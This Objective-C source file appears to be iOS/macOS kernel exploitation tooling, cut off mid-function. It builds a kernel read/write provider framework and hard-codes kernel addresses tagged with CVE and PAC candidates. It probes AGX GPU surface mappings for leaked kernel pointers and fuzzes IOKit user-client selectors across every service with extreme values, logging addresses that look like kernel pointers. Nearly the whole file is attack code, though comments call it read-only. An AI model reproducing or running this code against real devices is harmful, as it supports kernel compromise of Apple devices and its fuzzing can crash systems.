#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Metal/Metal.h>
#include <mach/mach.h>
#include <stdarg.h>
#include <string.h>
#include "kernel_rw.h"
#include "PanicPrevention.h"

/* Mock krw_provider_t test modu (0 = kapali, 1 = acik) */
#ifndef OBSERVER_MOCK_PROVIDER_ENABLED
#define OBSERVER_MOCK_PROVIDER_ENABLED 0
#endif

/* Salt-okunur IOKit ve IOSurface matris kontrolu (0 = kapali, 1 = acik) */
#ifndef OBSERVER_SURFACE_MATRIX_ENABLED
#define OBSERVER_SURFACE_MATRIX_ENABLED 1
#endif

/* AGX type=1 ve AppleJPEGDriver derin salt-okunur kontrolu (0 = kapali, 1 = acik) */
#ifndef OBSERVER_DEEP_PROBE_ENABLED
#define OBSERVER_DEEP_PROBE_ENABLED 1
#endif

/* Genisletilmis servis/secici taramasi (varsayilan 0: kontrollu calisma icin) */
#ifndef OBSERVER_EXHAUSTIVE_SCAN_ENABLED
#define OBSERVER_EXHAUSTIVE_SCAN_ENABLED 0
#endif

/* Tum IOService taramasi (varsayilan 0: uzun surme ve gurultuyu azaltmak icin) */
#ifndef OBSERVER_FULL_SWEEP_ENABLED
#define OBSERVER_FULL_SWEEP_ENABLED 0
#endif

/* Raporlarda gecen aday / referans adres ve sabitler (dogrulama amacli salt-okunur log) */
typedef struct {
    const char *tag;
    const char *cve_or_area;
    uint64_t addr;
} observer_addr_candidate_t;

static const observer_addr_candidate_t kCandidateAddrs[] = {
    { "COMP_ZLIB_27_2",      "CVE-2026-132470 (UNMAPPED)",  0xFFFFFFF008BCE040ULL },
    { "COMP_ZLIB_27_3",      "CVE-2026-132470 (UNMAPPED)",  0xFFFFFFF008BE52BCULL },
    { "USB_BOS_CAP_27_2",    "CVE-2026-132539 (UNMAPPED)",  0xFFFFFFF009B45DACULL },
    { "USB_BOS_CAP_27_3",    "CVE-2026-132539 (UNMAPPED)",  0xFFFFFFF009B82040ULL },
    { "ANE_STATS_27_0",      "processStatsBuffer (SHAPE)",  0x0000000008D2CDB8ULL },
    { "ANE_STATS_27_2",      "processStatsBuffer (SHAPE)",  0x0000000008CB5C6CULL },
    { "ANE_STATS_27_3",      "processStatsBuffer (SHAPE)",  0x0000000008DC1910ULL },
    { "ANE_STATS_SCALE",     "processStatsBuffer (SHAPE)",  0x0000000008D66290ULL },
    { "ANE_LIVEIN_27_2",     "CVE-2026-113923 (SHAPE)",     0xFFFFFFF008D40108ULL },
    { "ANE_LIVEIN_27_3",     "CVE-2026-113923 (SHAPE)",     0xFFFFFFF008D7CB5CULL },
    { "ANE_LIVEIN_OFF_27_3", "CVE-2026-113923 (SHAPE)",     0xFFFFFFF008D7E820ULL },
    { "PHYS_TO_KV_ENF_1",    "phystokv_reason (UNMAPPED)",  0xFFFFFFF00ADDCE58ULL },
    { "PHYS_TO_KV_ENF_2",    "phystokv_reason (UNMAPPED)",  0xFFFFFFF00ADDCE78ULL },
    { "HID_UC_V44_27_2",     "IOHIDFamily (UNMAPPED)",      0xFFFFFFF00A171D64ULL },
    { "HID_UC_V44_27_3",     "IOHIDFamily (UNMAPPED)",      0xFFFFFFF00A1AFA14ULL },
    { "PAC_CAND_1",          "CVE-2026-113926 (UNMAPPED)",  0xFFFFFFF00AC3E450ULL },
    { "PAC_CAND_2",          "CVE-2026-113926 (UNMAPPED)",  0xFFFFFFF00AE498B0ULL },
    { "PAC_CAND_3",          "CVE-2026-113926 (UNMAPPED)",  0xFFFFFFF00B2DECF8ULL },
    { "PAC_CAND_4",          "CVE-2026-113926 (UNMAPPED)",  0xFFFFFFF00B453434ULL }
};

static io_connect_t gConn = 0;
static io_connect_t gAgxConn = 0;
static uint32_t gCtrlSid = 0;
static uint32_t gF1Sid = 0;
static IOSurfaceRef gSurf = NULL;
static id<MTLDevice> gDev = nil;
static id<MTLCommandQueue> gQueue = nil;
static id<MTLBuffer> gF1Buf = nil;
static id<MTLBuffer> gScratchOutBuf = nil;
static id<MTLComputePipelineState> gRd64Pso = nil;

static uint64_t gAgxVa = 0;
static uint64_t gRawGpuVa = 0;
static uint64_t gAgxSpan = 0;

static const krw_provider_t *gCustomProvider = NULL;
static krw_log_callback_t gKrwLogCb = NULL;
static uint64_t gKernelBase = 0;
static uint64_t gKernelSlide = 0;

static bool gMockRuntimeFlag = (OBSERVER_MOCK_PROVIDER_ENABLED != 0);
static const uint64_t kMockKernelBase = 0xFFFFFF8000004000ULL;
static const uint64_t kMockKernelSlide = 0x0000000000000000ULL;

static void observer_log(NSString *fmt, ...);

static int mock_provider_init(uint64_t *out_kbase, uint64_t *out_kslide) {
    if (out_kbase) *out_kbase = kMockKernelBase;
    if (out_kslide) *out_kslide = kMockKernelSlide;
    observer_log(@"[MockProvider] init -> KBase=0x%llx KSlide=0x%llx",
                 (unsigned long long)kMockKernelBase,
                 (unsigned long long)kMockKernelSlide);
    return KRW_SUCCESS;
}

static uint64_t mock_provider_kread64(uint64_t kaddr) {
    uint64_t off = (kaddr >= kMockKernelBase) ? (kaddr - kMockKernelBase) : 0;
    uint32_t lo32 = 0x11220000U | (uint32_t)(off & 0xFFFFU);
    uint32_t hi32 = 0xAABB0000U | (uint32_t)((off >> 16) & 0xFFFFU);
    return ((uint64_t)hi32 << 32) | (uint64_t)lo32;
}

static void mock_provider_cleanup(void) {
    observer_log(@"[MockProvider] cleanup cagrildi.");
}

static const krw_provider_t kMockProvider = {
    .init = mock_provider_init,
    .kread64 = mock_provider_kread64,
    .kwrite64 = NULL,
    .cleanup = mock_provider_cleanup
};

static void sync_mock_provider_state(void) {
    if (gMockRuntimeFlag) {
        if (gCustomProvider != &kMockProvider) {
            krw_register_provider(&kMockProvider);
        }
    } else if (gCustomProvider == &kMockProvider) {
        krw_cleanup();
        gCustomProvider = NULL;
    }
}

void krw_set_mock_provider_enabled(bool enabled) {
    gMockRuntimeFlag = enabled;
    sync_mock_provider_state();
    observer_log(@"[MockProvider] calisma zamani bayragi -> %s", enabled ? "ACIK" : "KAPALI");
}

bool krw_is_mock_provider_enabled(void) {
    return gMockRuntimeFlag;
}

void krw_register_provider(const krw_provider_t *provider) {
    gCustomProvider = provider;
}

void krw_set_log_callback(krw_log_callback_t cb) {
    gKrwLogCb = cb;
}

static void observer_log(NSString *fmt, ...) {
    if (!fmt) return;
    va_list args;
    va_start(args, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);

    NSLog(@"[ObserverKRW] %@", msg);
    krw_log_callback_t cb = gKrwLogCb;
    if (cb) {
        NSString *tagged = [NSString stringWithFormat:@"[ObserverKRW] %@", msg];
        cb(tagged.UTF8String);
    }
}

uint64_t krw_get_kernel_base(void) { return gKernelBase; }
uint64_t krw_get_kernel_slide(void) { return gKernelSlide; }
uint64_t krw_get_agx_va(void) { return (gRawGpuVa != 0) ? gRawGpuVa : gAgxVa; }
uint64_t krw_get_agx_span(void) { return gAgxSpan; }

static bool verify_kernel_va_range(uint64_t va) {
    return (va >= 0xFFFFFF8000000000ULL && (va & 0x7ULL) == 0);
}

static uint64_t extract_kva_candidate(uint64_t val) {
    uint64_t untagged = val | 0xFFFF000000000000ULL;
    if ((val & 0xFF00000000000000ULL) != 0 &&
        untagged >= 0xFFFFFF8000000000ULL &&
        untagged < 0xFFFFFFFFFFFF0000ULL &&
        (untagged & 0x7ULL) == 0) {
        return untagged;
    }
    return 0;
}

static const char *classify_non_kva_word(uint64_t val) {
    if (val == 0) return "zero";
    if (val >= 0x100000000ULL && val < 0x2000000000ULL) return "u32_or_gpu_va";
    if (val >= 0x100000000ULL && val < 0x10000000000ULL) return "user_ptr_like";
    if (val <= 0x10000000ULL) return "size_or_flags";
    return "other_64bit";
}

static void audit_candidate_addresses(void) {
    size_t count = sizeof(kCandidateAddrs) / sizeof(kCandidateAddrs[0]);
    for (size_t i = 0; i < count; i++) {
        observer_addr_candidate_t item = kCandidateAddrs[i];
        bool validRange = verify_kernel_va_range(item.addr);
        bool policyOk = pp_validate_kernel_address(item.addr);

        if (gCustomProvider != NULL && gCustomProvider->kread64 != NULL && policyOk && pp_acquire_execution_lock()) {
            uint64_t word = gCustomProvider->kread64(item.addr);
            pp_release_execution_lock();
            observer_log(@"[AddrAudit:%s] %s addr=0x%llx range=%d policy=%d val=0x%llx",
                         item.tag, item.cve_or_area, (unsigned long long)item.addr,
                         validRange ? 1 : 0, policyOk ? 1 : 0, (unsigned long long)word);
        } else {
            observer_log(@"[AddrAudit:%s] %s addr=0x%llx range=%d policy=%d (kread64_pasif)",
                         item.tag, item.cve_or_area, (unsigned long long)item.addr,
                         validRange ? 1 : 0, policyOk ? 1 : 0);
        }
    }
}

static NSString *normal_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "</dict></plist>\n";
}

typedef struct {
    const char *tag;
    int64_t width;
    int64_t height;
    int64_t bpe;
    int64_t bytesPerRow;
    int64_t pixelFormat;
} surface_variant_t;

static NSString *build_surface_xml_variant(surface_variant_t v, int variantMode) {
    if (variantMode == 0) {
        if (v.bytesPerRow > 0) {
            return [NSString stringWithFormat:
                    @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
                    "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                    "<plist version=\"1.0\"><dict>"
                    "<key>IOSurfaceWidth</key><integer>%lld</integer>"
                    "<key>IOSurfaceHeight</key><integer>%lld</integer>"
                    "<key>IOSurfaceBytesPerElement</key><integer>%lld</integer>"
                    "<key>IOSurfacePixelFormat</key><integer>%lld</integer>"
                    "<key>IOSurfaceBytesPerRow</key><integer>%lld</integer>"
                    "</dict></plist>\n",
                    (long long)v.width, (long long)v.height,
                    (long long)v.bpe, (long long)v.pixelFormat, (long long)v.bytesPerRow];
        }
        return [NSString stringWithFormat:
                @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
                "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                "<plist version=\"1.0\"><dict>"
                "<key>IOSurfaceWidth</key><integer>%lld</integer>"
                "<key>IOSurfaceHeight</key><integer>%lld</integer>"
                "<key>IOSurfaceBytesPerElement</key><integer>%lld</integer>"
                "<key>IOSurfacePixelFormat</key><integer>%lld</integer>"
                "</dict></plist>\n",
                (long long)v.width, (long long)v.height,
                (long long)v.bpe, (long long)v.pixelFormat];
    }
    return normal_xml();
}

typedef struct {
    const char *label;
    int64_t width;
    int64_t height;
    int64_t bpe;
    int64_t bpr;
    int64_t pixelFormat;
} surface_matrix_spec_t;

static NSString *build_matrix_surface_xml(surface_matrix_spec_t spec) {
    if (spec.bpr > 0) {
        return [NSString stringWithFormat:
                @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
                "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                "<plist version=\"1.0\"><dict>"
                "<key>IOSurfaceWidth</key><integer>%lld</integer>"
                "<key>IOSurfaceHeight</key><integer>%lld</integer>"
                "<key>IOSurfaceBytesPerElement</key><integer>%lld</integer>"
                "<key>IOSurfaceBytesPerRow</key><integer>%lld</integer>"
                "<key>IOSurfacePixelFormat</key><integer>%lld</integer>"
                "</dict></plist>\n",
                (long long)spec.width, (long long)spec.height,
                (long long)spec.bpe, (long long)spec.bpr, (long long)spec.pixelFormat];
    }
    return [NSString stringWithFormat:
            @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
            "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
            "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
            "<plist version=\"1.0\"><dict>"
            "<key>IOSurfaceWidth</key><integer>%lld</integer>"
            "<key>IOSurfaceHeight</key><integer>%lld</integer>"
            "<key>IOSurfaceBytesPerElement</key><integer>%lld</integer>"
            "<key>IOSurfacePixelFormat</key><integer>%lld</integer>"
            "</dict></plist>\n",
            (long long)spec.width, (long long)spec.height,
            (long long)spec.bpe, (long long)spec.pixelFormat];
}

static uint32_t create_surface(io_connect_t conn, NSString *xml, kern_return_t *out_kr) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) return 0;

    uint64_t sc[1] = {0};
    uint8_t *info = calloc(1, 0xc68);
    if (!info) return 0;
    size_t isz = 0xc68;

    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    if (out_kr) *out_kr = kr;
    uint32_t sid = (kr == KERN_SUCCESS && isz >= 0x1c) ? *(uint32_t *)(info + 0x18) : 0;
    free(info);
    return sid;
}

static io_service_t find_agx_service(const char **out_name) {
    const char *candidates[] = {
        "AGXAcceleratorG14",
        "AGXAcceleratorG14P",
        "AGXAcceleratorG15",
        "AGXAccelerator",
        "IOAccelerator"
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(candidates[i]));
        if (svc != 0) {
            if (out_name) *out_name = candidates[i];
            return svc;
        }
    }
    if (out_name) *out_name = "none";
    return 0;
}

static void log_agx_word_details(uint32_t sid, const uint64_t words[6]) {
    observer_log(@"[AGXWords:sid=%u] w2=0x%llx(%s) w4=0x%llx(%s) w5_span=0x%llx",
                 sid,
                 (unsigned long long)words[2], classify_non_kva_word(words[2]),
                 (unsigned long long)words[4], classify_non_kva_word(words[4]),
                 (unsigned long long)words[5]);
}

static uint64_t agx_map_sid(uint32_t sid,
                            io_connect_t *out_ac,
                            uint64_t *out_span,
                            uint64_t *out_kva_cand,
                            kern_return_t *out_kr) {
    if (out_ac) *out_ac = 0;
    if (out_span) *out_span = 0;
    if (out_kva_cand) *out_kva_cand = 0;
    if (out_kr) *out_kr = KERN_FAILURE;

    const char *svcName = "none";
    io_service_t agx = find_agx_service(&svcName);
    if (!agx) return 0;

    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    if (kr != KERN_SUCCESS) {
        if (out_kr) *out_kr = kr;
        return 0;
    }

    uint8_t *in = calloc(1, 0x100);
    uint8_t *out_buf = calloc(1, 0x1000);
    if (!in || !out_buf) {
        free(in);
        free(out_buf);
        IOServiceClose(ac);
        return 0;
    }

    *(uint32_t *)(in + 0x00) = 0x82;
    *(uint32_t *)(in + 0x38) = sid;

    size_t osz = 0x1000;
    kr = IOConnectCallMethod(ac, 8, NULL, 0, in, 0x100, NULL, NULL, out_buf, &osz);
    uint64_t words[6] = {
        *(uint64_t *)(out_buf + 0x00),
        *(uint64_t *)(out_buf + 0x08),
        *(uint64_t *)(out_buf + 0x10),
        *(uint64_t *)(out_buf + 0x18),
        *(uint64_t *)(out_buf + 0x20),
        *(uint64_t *)(out_buf + 0x28)
    };
    observer_log(@"[AGXMap:sid=%u] kr=0x%x osz=0x%zx w=[0x%llx,0x%llx,0x%llx,0x%llx,0x%llx,0x%llx]",
                 sid, kr, osz, words[0], words[1], words[2], words[3], words[4], words[5]);
    log_agx_word_details(sid, words);

    for (size_t i = 0; i < 6; i++) {
        uint64_t c = extract_kva_candidate(words[i]);
        if (c != 0 && out_kva_cand && *out_kva_cand == 0) {
            *out_kva_cand = c;
        }
    }

    uint64_t ga = words[0];
    uint64_t sp = words[5];

    free(in);
    free(out_buf);

    if (out_kr) *out_kr = kr;
    if (out_span) *out_span = sp;

    if (kr != KERN_SUCCESS || ga == 0) {
        IOServiceClose(ac);
        return 0;
    }

    if (out_ac) *out_ac = ac;
    return ga;
}

#if OBSERVER_FULL_SWEEP_ENABLED
static void probe_every_service_and_param(void) {
    io_iterator_t iter = 0;
    kern_return_t ikr = IOServiceGetMatchingServices(0, IOServiceMatching("IOService"), &iter);
    if (ikr != KERN_SUCCESS || !iter) {
        observer_log(@"[FullSweep] IOService iterator alinamadi kr=0x%x", ikr);
        return;
    }

    uint64_t sweepVals[] = {
        0ULL, 1ULL, 2ULL, 4ULL, 8ULL, 0x10ULL, 0x100ULL, 0x1000ULL,
        0x4000ULL, 0x10000ULL, 0x100000ULL, 0x40000000ULL,
        0x7FFFFFFFULL, 0xFFFFFFFFULL, 0xFFFFFF8000000000ULL, 0xFFFFFFFFFFFFFFFFULL
    };
    size_t sweepSizes[] = { 0, 8, 16, 64, 256, 1024 };
    uint32_t svcCount = 0, openCount = 0, hitCount = 0;
    const uint32_t maxHitLogs = 120;

    io_service_t svc = 0;
    while ((svc = IOIteratorNext(iter)) != 0) {
        svcCount++;
        io_name_t className = {0};
        IOObjectGetClass(svc, className);

        for (uint32_t openType = 0; openType <= 8; openType++) {
            io_connect_t conn = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), openType, &conn);
            if (okr != KERN_SUCCESS || !conn) continue;
            openCount++;

            for (uint32_t sel = 0; sel <= 128; sel++) {
                for (size_t vi = 0; vi < sizeof(sweepVals) / sizeof(sweepVals[0]); vi++) {
                    uint64_t scIn[4] = {
                        sweepVals[vi],
                        (vi + 1 < sizeof(sweepVals) / sizeof(sweepVals[0])) ? sweepVals[vi + 1] : 0ULL,
                        (vi > 0) ? sweepVals[vi - 1] : 0ULL,
                        0x1ULL
                    };
                    uint64_t scOut[4] = {0};
                    uint32_t scOutCnt = 4;
                    uint8_t stOut[256] = {0};
                    size_t stSz = sizeof(stOut);

                    kern_return_t kr = IOConnectCallMethod(conn, sel, scIn, 4, NULL, 0,
                                                           scOut, &scOutCnt, stOut, &stSz);
                    uint64_t w0 = 0, w1 = 0, w2 = 0, w3 = 0;
                    memcpy(&w0, stOut + 0x00, sizeof(w0));
                    memcpy(&w1, stOut + 0x08, sizeof(w1));
                    memcpy(&w2, stOut + 0x10, sizeof(w2));
                    memcpy(&w3, stOut + 0x18, sizeof(w3));

                    uint64_t kva = extract_kva_candidate(scOut[0]);
                    if (!kva) kva = extract_kva_candidate(scOut[1]);
                    if (!kva) kva = extract_kva_candidate(w0);
                    if (!kva) kva = extract_kva_candidate(w1);
                    if (!kva) kva = extract_kva_candidate(w2);
                    if (!kva) kva = extract_kva_candidate(w3);

                    bool nonZero = (scOut[0] != 0 || scOut[1] != 0 || w0 != 0 || w1 != 0 || w2 != 0 || w3 != 0);
                    bool notable = (kr != (kern_return_t)0xe00002c2 &&
                                    kr != (kern_return_t)0xe00002bc &&
                                    kr != (kern_return_t)0xe00002c7);

                    if (kva != 0 || ((notable || nonZero) && hitCount < maxHitLogs)) {
                        hitCount++;
                        observer_log(@"[FullSweep:%s:t=%u:sel=%u:v=0x%llx] kr=0x%x sc=[0x%llx,0x%llx] w=[0x%llx,0x%llx] kva=0x%llx",
                                     className, openType, sel, (unsigned long long)sweepVals[vi],
                                     kr, scOut[0], scOut[1], w0, w1, (unsigned long long)kva);
                    }
                }

                for (size_t zi = 0; zi < sizeof(sweepSizes) / sizeof(sweepSizes[0]); zi++) {
                    size_t sz = sweepSizes[zi];
                    uint8_t *bufIn = (sz > 0) ? calloc(1, sz) : NULL;
                    if (bufIn && sz >= 16) {
                        *(uint64_t *)(bufIn + 0) = 0x1ULL;
                        *(uint64_t *)(bufIn + 8) = 0xFFFFFFFFFFFFFFFFULL;
                    }
                    uint64_t scOut[2] = {0};
                    uint32_t scOutCnt = 2;
                    uint8_t stOut[256] = {0};
                    size_t stSz = sizeof(stOut);

                    kern_return_t kr = IOConnectCallMethod(conn, sel, NULL, 0, bufIn, sz,
                                                           scOut, &scOutCnt, stOut, &stSz);
                    free(bufIn);

                    uint64_t w0 = 0, w1 = 0;
                    memcpy(&w0, stOut + 0x00, sizeof(w0));
                    memcpy(&w1, stOut + 0x08, sizeof(w1));

                    uint64_t kva = extract_kva_candidate(scOut[0]);
                    if (!kva) kva = extract_kva_candidate(w0);
                    if (!kva) kva = extract_kva_candidate(w1);

                    bool nonZero = (scOut[0] != 0 || w0 != 0 || w1 != 0);
                    bool notable = (kr != (kern_return_t)0xe00002c2 &&
                                    kr != (kern_return_t)0xe00002bc &&
                                    kr != (kern_return_t)0xe00002c7);

                    if (kva != 0 || ((notable || nonZero) && hitCount < maxHitLogs)) {
                        hitCount++;
                        observer_log(@"[FullSweep:%s:t=%u:sel=%u:sz=%zu] kr=0x%x sc0=0x%llx w=[0x%llx,0x%llx] kva=0x%llx",
                                     className, openType, sel, sz, kr, scOut[0], w0, w1, (unsigned long long)kva);
                    }
                }
            }
            IOServiceClose(conn);
        }
        IOObjectRelease(svc);
    }
    IOObjectRelease(iter);
    observer_log(@"[FullSweep] bitti: svcs=%u opens=%u hits=%u", svcCount, openCount, hitCount);
}
#endif

#if OBSERVER_EXHAUSTIVE_SCAN_ENABLED
static void probe_all_services_exhaustive(void) {
    const char *svcList[] = {
        "IOSurfaceRoot", "IOMobileFramebuffer", "AppleJPEGDriver", "AppleAVE2Driver",
        "AppleH13CamIn", "AppleSPU", "AppleSEPManager", "IOHIDSystem",
        "AGXAcceleratorG14", "AGXAcceleratorG14P", "AGXAccelerator", "IOAccelerator"
    };
    uint64_t scalarSweep[] = {
        0ULL, 1ULL, 2ULL, 4ULL, 8ULL, 0x10ULL, 0x1000ULL, 0x10000ULL,
        0x40000000ULL, 0xFFFFFFFFULL, 0xFFFFFF8000000000ULL, 0xFFFFFFFFFFFFFFFFULL
    };
    uint32_t loggedHits = 0;
    const uint32_t maxLoggedHits = 60;

    for (size_t i = 0; i < sizeof(svcList) / sizeof(svcList[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(svcList[i]));
        if (!svc) {
            observer_log(@"[AllProbe:svc=%s] bulunamadi", svcList[i]);
            continue;
        }
        for (uint32_t openType = 0; openType <= 4; openType++) {
            io_connect_t conn = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), openType, &conn);
            if (okr != KERN_SUCCESS || !conn) continue;

            for (uint32_t sel = 0; sel <= 64; sel++) {
                for (size_t si = 0; si < sizeof(scalarSweep) / sizeof(scalarSweep[0]); si++) {
                    uint64_t scIn[2] = { scalarSweep[si], (si + 1 < sizeof(scalarSweep) / sizeof(scalarSweep[0])) ? scalarSweep[si + 1] : 0ULL };
                    uint64_t scOut[4] = {0};
                    uint32_t scOutCnt = 4;
                    uint8_t stOut[128] = {0};
                    size_t stSz = sizeof(stOut);

                    kern_return_t kr = IOConnectCallMethod(conn, sel, scIn, 2, NULL, 0,
                                                           scOut, &scOutCnt, stOut, &stSz);
                    uint64_t w0 = 0, w1 = 0;
                    memcpy(&w0, stOut + 0, sizeof(w0));
                    memcpy(&w1, stOut + 8, sizeof(w1));

                    uint64_t kvaHit = extract_kva_candidate(scOut[0]);
                    if (!kvaHit) kvaHit = extract_kva_candidate(scOut[1]);
                    if (!kvaHit) kvaHit = extract_kva_candidate(w0);
                    if (!kvaHit) kvaHit = extract_kva_candidate(w1);

                    bool nonZero = (scOut[0] != 0 || scOut[1] != 0 || w0 != 0 || w1 != 0);
                    bool notableKr = (kr != (kern_return_t)0xe00002c2 &&
                                      kr != (kern_return_t)0xe00002bc &&
                                      kr != (kern_return_t)0xe00002c7);

                    if (kvaHit != 0 || ((notableKr || nonZero) && loggedHits < maxLoggedHits)) {
                        loggedHits++;
                        observer_log(@"[AllProbe:%s:t=%u:sel=%u:sc=0x%llx] kr=0x%x scOut=[0x%llx,0x%llx] w=[0x%llx,0x%llx] kva=0x%llx",
                                     svcList[i], openType, sel, (unsigned long long)scalarSweep[si],
                                     kr, scOut[0], scOut[1], w0, w1, (unsigned long long)kvaHit);
                    }
                }
            }
            IOServiceClose(conn);
        }
        IOObjectRelease(svc);
    }
    observer_log(@"[AllProbe] tarama tamamlandi (toplam loggedHits=%u).", loggedHits);
}
#endif

#if OBSERVER_DEEP_PROBE_ENABLED
static void probe_agx_type1_selectors_and_cmds(uint32_t sampleSid) {
    const char *svcName = "none";
    io_service_t agx = find_agx_service(&svcName);
    if (!agx) {
        observer_log(@"[AGXProbe] AGX servisi bulunamadi.");
        return;
    }

    io_connect_t ac = 0;
    kern_return_t okr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    if (okr != KERN_SUCCESS || !ac) {
        observer_log(@"[AGXProbe:%s] type=1 IOServiceOpen kr=0x%x", svcName, okr);
        return;
    }

    uint32_t cmdCodes[] = { 0x82U, 0x00U, 0x01U, 0x02U, 0x80U, 0x81U, 0x83U, 0x84U };
    uint32_t notableCount = 0;

    for (uint32_t sel = 0; sel <= 32; sel++) {
        for (size_t ci = 0; ci < sizeof(cmdCodes) / sizeof(cmdCodes[0]); ci++) {
            uint8_t in[0x100] = {0};
            uint8_t outBuf[0x200] = {0};
            size_t osz = sizeof(outBuf);

            *(uint32_t *)(in + 0x00) = cmdCodes[ci];
            *(uint32_t *)(in + 0x38) = sampleSid;

            kern_return_t kr = IOConnectCallMethod(ac, sel, NULL, 0, in, sizeof(in),
                                                   NULL, NULL, outBuf, &osz);
            uint64_t o0 = 0, o1 = 0, o2 = 0, o3 = 0;
            memcpy(&o0, outBuf + 0x00, sizeof(o0));
            memcpy(&o1, outBuf + 0x08, sizeof(o1));
            memcpy(&o2, outBuf + 0x10, sizeof(o2));
            memcpy(&o3, outBuf + 0x18, sizeof(o3));

            bool nonZeroOut = (o0 != 0 || o1 != 0 || o2 != 0 || o3 != 0);
            bool unusualKr = (kr != (kern_return_t)0xe00002c2 &&
                              kr != (kern_return_t)0xe00002bc &&
                              kr != (kern_return_t)0xe00002c7);

            if (unusualKr || nonZeroOut) {
                notableCount++;
                if (notableCount <= 24) {
                    observer_log(@"[AGXProbe:%s:sel=%u:cmd=0x%x] kr=0x%x osz=0x%zx o=[0x%llx,0x%llx,0x%llx,0x%llx]",
                                 svcName, sel, cmdCodes[ci], kr, osz, o0, o1, o2, o3);
                }
            }
        }
    }

    observer_log(@"[AGXProbe:%s] type=1 tarama bitti (notable=%u).", svcName, notableCount);
    IOServiceClose(ac);
}

static void probe_jpeg_registry_and_extra_structs(void) {
    io_service_t s = IOServiceGetMatchingService(0, IOServiceMatching("AppleJPEGDriver"));
    if (!s) {
        observer_log(@"[JPEGDeep] AppleJPEGDriver servisi bulunamadi.");
        return;
    }

    CFMutableDictionaryRef props = NULL;
    kern_return_t pkr = IORegistryEntryCreateCFProperties(s, &props, kCFAllocatorDefault, 0);
    if (pkr == KERN_SUCCESS && props) {
        CFIndex keyCount = CFDictionaryGetCount(props);
        observer_log(@"[JPEGDeep:Reg] CreateCFProperties kr=0x%x keys=%ld", pkr, (long)keyCount);
        CFRelease(props);
    } else {
        observer_log(@"[JPEGDeep:Reg] CreateCFProperties kr=0x%x", pkr);
    }

    io_connect_t conn = 0;
    kern_return_t okr = IOServiceOpen(s, mach_task_self(), 0, &conn);
    IOObjectRelease(s);
    if (okr != KERN_SUCCESS || !conn) {
        observer_log(@"[JPEGDeep:Reg] IOServiceOpen kr=0x%x", okr);
        return;
    }

    size_t extraSizes[] = { 16, 32, 128, 512 };
    uint32_t targetSels[] = { 0, 1, 2, 3, 4, 8, 16 };

    for (size_t si = 0; si < sizeof(targetSels) / sizeof(targetSels[0]); si++) {
        uint32_t sel = targetSels[si];
        for (size_t zi = 0; zi < sizeof(extraSizes) / sizeof(extraSizes[0]); zi++) {
            size_t inSz = extraSizes[zi];
            uint8_t *stIn = calloc(1, inSz);
            if (!stIn) continue;

            *(uint32_t *)(stIn + 0) = (uint32_t)inSz;
            if (inSz >= 16) {
                *(uint32_t *)(stIn + 4) = 64;
                *(uint32_t *)(stIn + 8) = 64;
                *(uint32_t *)(stIn + 12) = 1111970369;
            }

            uint64_t scOut[4] = {0};
            uint32_t scCnt = 4;
            uint8_t stOut[256] = {0};
            size_t stSz = sizeof(stOut);

            kern_return_t kr = IOConnectCallMethod(conn, sel, NULL, 0, stIn, inSz,
                                                   scOut, &scCnt, stOut, &stSz);
            uint64_t w0 = 0, w1 = 0;
            memcpy(&w0, stOut + 0, sizeof(w0));
            memcpy(&w1, stOut + 8, sizeof(w1));

            if (kr != (kern_return_t)0xe00002c2 || scOut[0] != 0 || scOut[1] != 0 || w0 != 0 || w1 != 0) {
                observer_log(@"[JPEGDeep:Extra:sel=%u:in=%zu] kr=0x%x sc=[0x%llx,0x%llx] w=[0x%llx,0x%llx] sz=0x%zx",
                             sel, inSz, kr, scOut[0], scOut[1], w0, w1, stSz);
            }

            free(stIn);
        }
    }

    IOServiceClose(conn);
}
#endif

static kern_return_t query_connect_attr_stub(io_connect_t connect, const char *attr, uint64_t *val) {
    (void)connect;
    (void)attr;
    if (val) *val = 0;
    return KERN_NOT_SUPPORTED;
}

#if OBSERVER_SURFACE_MATRIX_ENABLED
static void probe_iokit_interface_matrix(io_connect_t surfConn) {
    const char *services[] = {
        "IOMobileFramebuffer", "AppleJPEGDriver", "IOSurfaceRoot",
        "AGXAcceleratorG14", "AGXAcceleratorG14P", "AGXAccelerator"
    };

    for (size_t i = 0; i < sizeof(services) / sizeof(services[0]); i++) {
